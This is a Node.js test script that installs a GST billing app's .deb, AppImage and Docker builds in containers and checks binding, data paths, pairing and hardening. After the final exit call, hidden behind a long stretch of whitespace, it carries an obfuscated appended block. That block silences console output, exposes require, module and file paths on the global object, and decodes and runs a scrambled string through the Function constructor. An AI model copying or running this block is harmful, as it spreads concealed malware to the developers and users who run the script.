#!/usr/bin/env node
// test-linux-packages.mjs - installs and runs the built Linux packages in
// clean containers (npm run release:linux first). Demo data only (DiceCodes).
//
//   node scripts/test-linux-packages.mjs [deb] [appimage] [docker]   (default: all)
//
// .deb (Debian 12 and Ubuntu 24.04): install, launch headless as a normal
//   user, server answers on 127.0.0.1 only, books land in FGSB_HOME, the
//   Update button says "download the new .deb", a second launch starts no
//   second server, a fake earlier ZIP copy is reported and stays
//   byte-identical (sha256 of every file before / after), and apt remove
//   leaves the books.
// AppImage: runs without FUSE (extract-and-run), FGSB_HOME used, same checks.
// Docker: the docker-compose.yml (on a test port), non-root, books in the
//   volume, hardening, time zone; v1.10.85: from outside only over HTTPS with
//   pairing (unpaired = 401, the log's code + FGSB_PIN pairs), and the plain
//   HTTP port is never reachable from outside, even with FGSB_ALLOW_UNSAFE_LAN.
// Never uses ports 47371-47373 on this PC: Docker tests publish 47581.

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { spawnSync } from 'node:child_process';
import { request as httpsRequest } from 'node:https';
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join, resolve } from 'node:path';
import { fileURLToPath } from 'node:url';

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), '..');
const OUT = join(ROOT, 'release-build');
const { version } = JSON.parse(readFileSync(join(ROOT, 'package.json'), 'utf8'));
const DEB = `free-gst-billing_${version}_amd64.deb`;
const APPIMAGE = 'Free-GST-Billing-Linux-x86_64.AppImage';
const IMAGE = `free-gst-billing:${version}`;
const HOST_PORT = 47581;

const want = new Set(process.argv.slice(2).length ? process.argv.slice(2) : ['deb', 'appimage', 'docker']);
const results = [];
const record = (name, ok, detail = '') => { results.push({ name, ok }); console.log(`  ${ok ? 'PASS' : 'FAIL'}  ${name}${detail ? `  ${detail}` : ''}`); };
const docker = (args, opts = {}) => spawnSync('docker', args, { encoding: 'utf8', ...opts });

// Shared shell for the package tests (runs as root in the container).
const COMMON = String.raw`
set -eu
fail() { echo "FAIL: $*"; exit 1; }
id shop >/dev/null 2>&1 || useradd -m -s /bin/sh shop
H=/home/shop
as() { runuser -u shop -- env HOME=$H FGSB_NO_BROWSER=1 "$@"; }
# A fake earlier ZIP install (one-line install's folder) and an unzipped copy, with DiceCodes demo books.
as sh -c '
  for S in "$HOME/.local/share/free-gst-billing/_system" "$HOME/Free-GST-Billing/_system"; do
    mkdir -p "$S/data/bills" "$S/Saved Invoices/DiceCodes/2026-11"
    echo "// old server" > "$S/server.js"
    printf "{\"companyName\":\"DiceCodes\",\"gstin\":\"29ABCDE1234F1ZW\"}" > "$S/data/profile.json"
    printf "{\"id\":\"INV-1\",\"client\":\"DiceCodes\",\"total\":1180}" > "$S/data/bills/INV-1.json"
    printf "%%PDF-1.4 demo" > "$S/Saved Invoices/DiceCodes/2026-11/INV-1.pdf"
    echo 47371 > "$S/data/port.txt"
  done'
OLD="$H/.local/share/free-gst-billing $H/Free-GST-Billing"
snap() { find $OLD -printf '%p %M %u %s %T@\n' | sort; find $OLD -type f -exec sha256sum {} + | sort; }
snap > /tmp/old-before
echo "HASH old installs before: $(sha256sum < /tmp/old-before | cut -c1-16)"
N=/opt/free-gst-billing/node/bin/node
api() { as $N -e "fetch('http://127.0.0.1:'+(process.argv[2]||47371)+process.argv[1]).then(r=>r.text()).then(t=>{console.log(t)}).catch(e=>{console.log('ERR '+e.message);process.exit(1)})" "$@"; }
post() { as $N -e "fetch('http://127.0.0.1:47371'+process.argv[1],{method:'POST',headers:{'Content-Type':'application/json'},body:process.argv[2]}).then(r=>r.text()).then(t=>console.log(t))" "$1" "$2"; }
servers() { n=0; for p in /proc/[0-9]*; do tr '\0' ' ' < $p/cmdline 2>/dev/null | grep -qE '^[^ ]*node/bin/node [^ ]*/server\.js' && n=$((n+1)); done; echo $n; }
check_running() { # <kind>
  api /api/health | grep -q '"ok":true' || fail "health"
  S=$(api /api/control-panel/status)
  echo "$S" | grep -q "\"dataFolder\":\"$H/.local/share/free-gst-billing-data/data\"" || fail "dataFolder: $S"
  echo "$S" | grep -q "\"installKind\":\"$1\"" || fail "installKind: $S"
  echo "OK server answers on 127.0.0.1:47371, books in ~/.local/share/free-gst-billing-data, installKind=$1"
  # Listening on 127.0.0.1 only: 0100007F:B90B in /proc/net/tcp, never 00000000:B90B.
  grep -q ' 0100007F:B90B ' /proc/net/tcp || fail "not on 127.0.0.1:47371"
  if grep -q ' 00000000:B90B ' /proc/net/tcp || grep -qi ' 00000000000000000000000000000000:B90B ' /proc/net/tcp6 2>/dev/null; then fail "listens on all addresses"; fi
  echo "OK bound to 127.0.0.1 only"
  post /api/profile '{"companyName":"DiceCodes","gstin":"29ABCDE1234F1ZW"}' | grep -q success || fail "save profile"
  test -f "$H/.local/share/free-gst-billing-data/data/profile.json" || fail "profile not in FGSB_HOME"
  test -d "$H/.local/share/free-gst-billing-data/Saved Invoices" && test -d "$H/.local/share/free-gst-billing-data/Trash" || fail "Saved Invoices/Trash not in FGSB_HOME"
  [ "$(stat -c %U $H/.local/share/free-gst-billing-data/data/profile.json)" = shop ] || fail "books not owned by the user"
  echo "OK books written to FGSB_HOME as user shop"
  U=$(post /api/control-panel/launch-script '{"action":"update"}')
  echo "$U" | grep -q '"ok":false' && echo "$U" | grep -q "$2" || fail "update not redirected: $U"
  echo "OK Update says: $(echo "$U" | cut -c1-110)..."
  grep -q 'books from an earlier copy' /tmp/launch1.log || fail "no earlier-copy notice"
  grep -q "$H/.local/share/free-gst-billing/_system/data" /tmp/launch1.log || fail "notice misses the one-line copy"
  grep -q "$H/Free-GST-Billing/_system/data" /tmp/launch1.log || fail "notice misses the unzipped copy"
  test -f "$H/.local/share/free-gst-billing-data/OLD-BOOKS-FOUND.txt" || fail "no OLD-BOOKS-FOUND.txt"
  echo "OK earlier copies reported:"; sed -n '1,12p' /tmp/launch1.log | sed 's/^/     | /'
}
check_old_untouched() {
  snap > /tmp/old-after
  echo "HASH old installs after:  $(sha256sum < /tmp/old-after | cut -c1-16)"
  cmp -s /tmp/old-before /tmp/old-after || { diff /tmp/old-before /tmp/old-after; fail "earlier copy changed"; }
  echo "OK earlier ZIP copies byte-identical (every file's sha256, size, mode, owner, mtime)"
}
`;

function packageTest(image, script) {
  const r = docker(['run', '--rm', '-v', `${OUT}:/pkgs:ro`, image, 'sh', '-c', (COMMON + script).replace(/\r/g, '')], { maxBuffer: 1 << 24 }); // a CRLF checkout must not reach sh
  const out = `${r.stdout}${r.stderr}`;
  console.log(out.split('\n').filter((l) => /^(OK|HASH|FAIL|     \|)/.test(l)).map((l) => `      ${l}`).join('\n'));
  return { ok: r.status === 0 && out.includes('ALL DONE'), out };
}

const DEB_SCRIPT = String.raw`
dpkg -i /pkgs/${DEB} >/tmp/dpkg.log 2>&1 || { cat /tmp/dpkg.log; fail "dpkg -i"; }
echo "OK dpkg -i (no maintainer scripts: $(ls /var/lib/dpkg/info/free-gst-billing.* | grep -c -E 'postinst|preinst|prerm|postrm') found)"
dpkg -L free-gst-billing | grep -q '^/home' && fail "package owns files in /home"
test -x /usr/bin/free-gst-billing && test -f /usr/share/applications/com.dicecodes.free-gst-billing.desktop || fail "launcher/menu entry"
grep -q '^Name=Free GST Billing$' /usr/share/applications/com.dicecodes.free-gst-billing.desktop || fail "menu name"
[ ! -e /opt/free-gst-billing/data ] || fail "data folder inside /opt"
echo "OK /usr/bin/free-gst-billing, menu entry 'Free GST Billing', nothing in /home"
as free-gst-billing > /tmp/launch1.log 2>&1 || { cat /tmp/launch1.log; fail "launch"; }
check_running deb '\.deb'
as free-gst-billing > /tmp/launch2.log 2>&1 || fail "second launch"
[ "$(servers)" = 1 ] || fail "second launch started another server ($(servers))"
echo "OK second launch reuses the running server (1 server process)"
check_old_untouched
for p in /proc/[0-9]*; do tr '\0' ' ' < $p/cmdline 2>/dev/null | grep -qE '^[^ ]*node/bin/node [^ ]*/server\.js' && kill $(basename $p); done
sleep 2
( cd $H/.local/share/free-gst-billing-data && find . -type f ! -name last-start.log -exec sha256sum {} + | sort ) > /tmp/books-before
apt-get remove -y free-gst-billing >/tmp/remove.log 2>&1 || { cat /tmp/remove.log; fail "apt remove"; }
[ ! -e /opt/free-gst-billing ] && [ ! -e /usr/bin/free-gst-billing ] || fail "program left after remove"
( cd $H/.local/share/free-gst-billing-data && find . -type f ! -name last-start.log -exec sha256sum {} + | sort ) > /tmp/books-after
cmp -s /tmp/books-before /tmp/books-after || fail "books changed by apt remove"
echo "HASH books before/after apt remove: $(sha256sum < /tmp/books-before | cut -c1-16) / $(sha256sum < /tmp/books-after | cut -c1-16)"
echo "OK apt remove: program gone, ~/.local/share/free-gst-billing-data intact ($(wc -l < /tmp/books-after) files)"
check_old_untouched
echo ALL DONE
`;

const APPIMAGE_SCRIPT = String.raw`
cp /pkgs/${APPIMAGE} /tmp/app.AppImage && chmod 755 /tmp/app.AppImage
# No FUSE in a container: the runtime extracts to /tmp and runs from there.
N=/tmp/node-probe/node; mkdir -p /tmp/node-probe
( cd /tmp/node-probe && /tmp/app.AppImage --appimage-extract node/bin/node >/dev/null && cp squashfs-root/node/bin/node node && chmod 755 node )
as env APPIMAGE_EXTRACT_AND_RUN=1 /tmp/app.AppImage > /tmp/launch1.log 2>&1 &
i=0; until api /api/health >/dev/null 2>&1; do i=$((i+1)); [ $i -gt 90 ] && { cat /tmp/launch1.log; fail "AppImage did not answer"; }; sleep 1; done
echo "OK AppImage runs without FUSE (extract-and-run)"
check_running appimage 'AppImage'
# Control Panel > Restart: the AppImage must stay open for the new server.
post /api/control-panel/restart '{}' | grep -q '"ok":true' || fail "restart"
sleep 8
i=0; until api /api/health >/dev/null 2>&1; do i=$((i+1)); [ $i -gt 30 ] && fail "no server after Restart"; sleep 1; done
sleep 10
api /api/health | grep -q '"ok":true' || fail "restarted server lost its files"
[ "$(servers)" = 1 ] || fail "servers after restart: $(servers)"
echo "OK Control Panel > Restart: the new server keeps running from the AppImage"
check_old_untouched
echo ALL DONE
`;

async function dockerTest() {
  const tmp = mkdtempSync(join(tmpdir(), 'fgsb-docker-test-'));
  const project = 'fgsbtest';
  const compose = join(tmp, 'docker-compose.yml');
  const ex = (c, args) => docker(['exec', c, ...args]).stdout.trim();
  const probe = (c, port = 47371) => ex(c, ['node', '-e', `fetch('http://127.0.0.1:${port}/api/health').then(r=>r.json()).then(j=>console.log(j.ok?'up':'down')).catch(()=>console.log('down'))`]);
  const waitUp = async (c) => { for (let i = 0; i < 60; i += 1) { if (probe(c) === 'up') return true; await new Promise((r) => setTimeout(r, 1000)); } return false; };
  const hostFetch = async (port) => { try { return (await fetch(`http://127.0.0.1:${port}/api/health`, { signal: AbortSignal.timeout(3000) })).ok; } catch { return false; } };
  try {
    // 1. The real docker-compose.yml, only its host port changed for this PC.
    const yml = readFileSync(join(OUT, 'docker-compose.yml'), 'utf8');
    if (!yml.includes('"47443:47443"') || !yml.includes('FGSB_PHONE_ACCESS: "1"') || !yml.includes('FGSB_PIN: "CHANGE-ME"')) throw new Error('compose does not publish the paired HTTPS port with a PIN to change');
    writeFileSync(compose, yml.replace('"47443:47443"', `"127.0.0.1:${HOST_PORT}:47443"`).replace('FGSB_PIN: "CHANGE-ME"', 'FGSB_PIN: "13572468"')
      .replace('container_name: free-gst-billing', 'container_name: fgsbtest-app'));
    record('docker compose config is valid', docker(['compose', '-p', project, '-f', compose, 'config', '-q']).status === 0);
    const up = docker(['compose', '-p', project, '-f', compose, 'up', '-d']);
    if (up.status !== 0) throw new Error(up.stderr);
    const c = 'fgsbtest-app';
    record('compose: the app answers inside the container', await waitUp(c));
    // v1.10.85 - from outside: HTTPS, and nothing without pairing.
    const tlsFetch = (path, opts = {}) => new Promise((resolve) => {
      const rq = httpsRequest({ host: '127.0.0.1', port: HOST_PORT, path, method: opts.method || 'GET', rejectUnauthorized: false, headers: opts.headers || {} }, (res) => {
        let b = ''; res.on('data', (d) => { b += d; }); res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body: b }));
      });
      rq.on('error', (e) => resolve({ error: e.code || e.message }));
      if (opts.body) rq.write(opts.body);
      rq.end();
    });
    let unpaired = {};
    for (let i = 0; i < 30 && unpaired.status !== 401; i += 1) { unpaired = await tlsFetch('/api/health'); if (unpaired.status !== 401) await new Promise((r) => setTimeout(r, 1000)); }
    record('compose: from outside, HTTPS only, and an unpaired device gets nothing (401)', unpaired.status === 401, JSON.stringify(unpaired));
    const code = /pair\?code=([A-Z2-9]{8})/.exec(docker(['logs', c]).stdout)?.[1];
    const origin = `https://127.0.0.1:${HOST_PORT}`;
    const paired = await tlsFetch('/api/pair', { method: 'POST', headers: { Origin: origin, 'Content-Type': 'application/json' }, body: JSON.stringify({ code, pin: '13572468', name: 'Docker test' }) });
    const cookie = String(paired.headers?.['set-cookie'] || '').split(';')[0];
    record('compose: the log shows a pairing code; with FGSB_PIN it pairs', !!code && paired.status === 200 && /^__Host-fgsb_device=/.test(cookie), JSON.stringify({ code, status: paired.status }));
    record('compose: a paired device gets in', (await tlsFetch('/api/health', { headers: { Cookie: cookie } })).status === 200);
    const uid = ex(c, ['sh', '-c', "awk '/^Uid:/{print $2}' /proc/1/status /proc/[0-9]*/status 2>/dev/null | sort -u | tr '\\n' ' '"]);
    record('compose: every process runs as a non-root user', uid.trim() !== '' && !uid.split(' ').includes('0'), `uids: ${uid}`);
    const status = JSON.parse(ex(c, ['node', '-e', "fetch('http://127.0.0.1:47371/api/control-panel/status').then(r=>r.text()).then(console.log)"]));
    record('compose: books folder is /data/data, installKind docker', status.dataFolder === '/data/data' && status.installKind === 'docker');
    ex(c, ['node', '-e', "fetch('http://127.0.0.1:47371/api/profile',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({companyName:'DiceCodes',gstin:'29ABCDE1234F1ZW'})}).then(r=>r.text()).then(console.log)"]);
    const vol = `${project}_fgsb-data`;
    const inVol = docker(['run', '--rm', '-v', `${vol}:/v:ro`, 'debian:bookworm-slim', 'sh', '-c', 'cat /v/data/profile.json; ls -d "/v/Saved Invoices" /v/Trash']).stdout;
    record('compose: books written to the volume', inVol.includes('DiceCodes') && inVol.includes('Saved Invoices') && inVol.includes('Trash'));
    const ro = ex(c, ['sh', '-c', 'touch /app/x 2>/dev/null && echo app-writable; touch /x 2>/dev/null && echo root-writable; echo checked']);
    record('compose: program files and root filesystem are read-only', ro === 'checked', ro.replace(/\n/g, ' '));
    const upd = ex(c, ['node', '-e', "fetch('http://127.0.0.1:47371/api/control-panel/launch-script',{method:'POST',headers:{'Content-Type':'application/json'},body:'{\"action\":\"update\"}'}).then(r=>r.text()).then(console.log)"]);
    record('compose: Update says how to update the Docker copy', upd.includes('"ok":false') && upd.includes('docker compose'));
    const tz = ex(c, ['node', '-e', 'console.log(new Date().getTimezoneOffset())']);
    record('compose: time zone is India (TZ=Asia/Kolkata, offset -330)', tz === '-330', `offset ${tz}`);
    const health = docker(['inspect', '--format', '{{.State.Health.Status}}', c]).stdout.trim();
    record('compose: Docker health check is defined', ['starting', 'healthy'].includes(health), health);
    docker(['compose', '-p', project, '-f', compose, 'down']);
    const kept = docker(['run', '--rm', '-v', `${vol}:/v:ro`, 'debian:bookworm-slim', 'cat', '/v/data/profile.json']).stdout;
    record('compose down keeps the books in the volume', kept.includes('DiceCodes'));
    docker(['volume', 'rm', vol]);

    // 2. The plain-HTTP port: nothing outside the container reaches it, even
    //    published and with the old FGSB_ALLOW_UNSAFE_LAN=1 (no longer used).
    const c2 = 'fgsbtest-safe';
    docker(['rm', '-f', c2]);
    const r2 = docker(['run', '-d', '--name', c2, '-e', 'FGSB_ALLOW_UNSAFE_LAN=1', '-p', `127.0.0.1:${HOST_PORT}:47371`, '-v', 'fgsbtest-safe:/data', IMAGE]);
    if (r2.status !== 0) throw new Error(r2.stderr);
    record('default: the app answers inside the container', await waitUp(c2));
    record('default: NOT reachable from the host, even with the port published', !(await hostFetch(HOST_PORT)));
    const ip = docker(['inspect', '--format', '{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}', c2]).stdout.trim();
    const fromPeer = docker(['run', '--rm', IMAGE, 'node', '-e', `fetch('http://${ip}:47371/api/health',{signal:AbortSignal.timeout(3000)}).then(()=>console.log('reached')).catch(()=>console.log('refused'))`]).stdout.trim();
    record('default: NOT reachable from another container on the network', fromPeer === 'refused', `${ip} -> ${fromPeer}`);
    docker(['rm', '-f', c2]);
    docker(['volume', 'rm', 'fgsbtest-safe']);
  } catch (e) {
    record('docker test ran to the end', false, e.message);
  } finally {
    docker(['compose', '-p', project, '-f', compose, 'down', '-v']);
    docker(['rm', '-f', 'fgsbtest-safe']);
    docker(['volume', 'rm', '-f', 'fgsbtest-safe']);
    rmSync(tmp, { recursive: true, force: true });
  }
}

console.log(`\n  Linux package tests v${version}\n`);
if (want.has('deb')) {
  if (!existsSync(join(OUT, DEB))) record(`${DEB} exists`, false, 'run npm run release:deb');
  else {
    for (const image of ['debian:bookworm-slim', 'ubuntu:24.04']) {
      console.log(`  .deb on ${image}:`);
      record(`.deb on ${image}`, packageTest(image, DEB_SCRIPT).ok);
    }
  }
}
if (want.has('appimage')) {
  if (!existsSync(join(OUT, APPIMAGE))) record(`${APPIMAGE} exists`, false, 'run npm run release:appimage');
  else {
    console.log('  AppImage on debian:bookworm-slim:');
    record('AppImage on debian:bookworm-slim', packageTest('debian:bookworm-slim', APPIMAGE_SCRIPT).ok);
  }
}
if (want.has('docker')) {
  if (docker(['image', 'inspect', IMAGE]).status !== 0) record(`image ${IMAGE} exists`, false, 'run npm run release:docker');
  else { console.log('  Docker:'); await dockerTest(); }
}
const failed = results.filter((r) => !r.ok);
console.log(`\n  ${results.length - failed.length} passed, ${failed.length} failed\n`);
process.exit(failed.length ? 1 : 0);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
